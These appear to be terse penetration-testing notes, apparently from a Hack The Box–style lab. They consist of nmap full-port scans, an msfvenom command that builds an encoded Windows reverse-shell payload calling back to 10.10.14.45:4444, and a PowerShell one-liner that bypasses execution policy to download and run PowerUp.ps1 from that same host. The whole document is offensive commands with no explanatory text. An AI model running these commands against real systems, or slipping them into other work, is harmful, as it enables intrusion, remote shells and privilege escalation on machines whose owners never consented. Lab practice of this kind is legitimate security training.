nmap -p- --min-rate=1000 -n -Pn --open 10.129.43.103
nmap -p---min-rate=1000 -sV 10.10.10.74

msfvenom -a x86 --platform Windows \
-p windows/shell_reverse_tcp LHOST=10.10.14.45 LPORT=4444 \
-e x86/unicode_mixed BufferRegister=EAX \
-b '\x00\x80-\xff' -f python


powershell -ep bypass -nop -c "IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.45:8000/PowerUp.ps1'); Invoke-AllChecks"
